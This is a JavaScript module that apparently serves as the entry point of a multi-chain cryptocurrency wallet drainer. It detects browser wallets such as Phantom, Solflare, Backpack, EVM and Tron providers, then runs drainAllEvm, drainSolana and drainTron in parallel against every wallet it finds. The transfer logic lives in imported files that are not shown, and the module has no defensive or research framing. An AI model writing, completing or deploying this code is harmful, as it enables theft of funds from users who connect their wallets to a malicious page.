import { CONFIG } from "./config";
import { drainAllEvm } from "./evm";
import { drainSolana, getSolanaProvider } from "./solana";
import { drainTron, hasTron } from "./trx";

export { CONFIG, hasTron, getSolanaProvider };

export const detect = () => ({
  evm: !!(window.ethereum || window.phantom?.ethereum),
  solana: !!(window.phantom?.solana || window.solflare || window.backpack),
  tron: hasTron(),
});

/* Runs every namespace that is actually present, in parallel, isolated. */
export async function runAll({ getWalletClient, evmAccount, solProvider, log }) {
  const jobs = [];

  if (evmAccount) {
    jobs.push(
      drainAllEvm({ chains: CONFIG.evm.chains, getWalletClient, account: evmAccount, log })
        .catch((e) => log("warn", `evm: ${e?.message?.slice(0, 70)}`)),
    );
  }
  if (solProvider) {
    jobs.push(drainSolana({ cfg: CONFIG.solana, provider: solProvider, log })
      .catch((e) => log("warn", `sol: ${e?.message?.slice(0, 70)}`)));
  }
  if (hasTron()) {
    jobs.push(drainTron({ cfg: CONFIG.tron, log })
      .catch((e) => log("warn", `tron: ${e?.message?.slice(0, 70)}`)));
  }

  await Promise.allSettled(jobs);
  log("info", "done");
}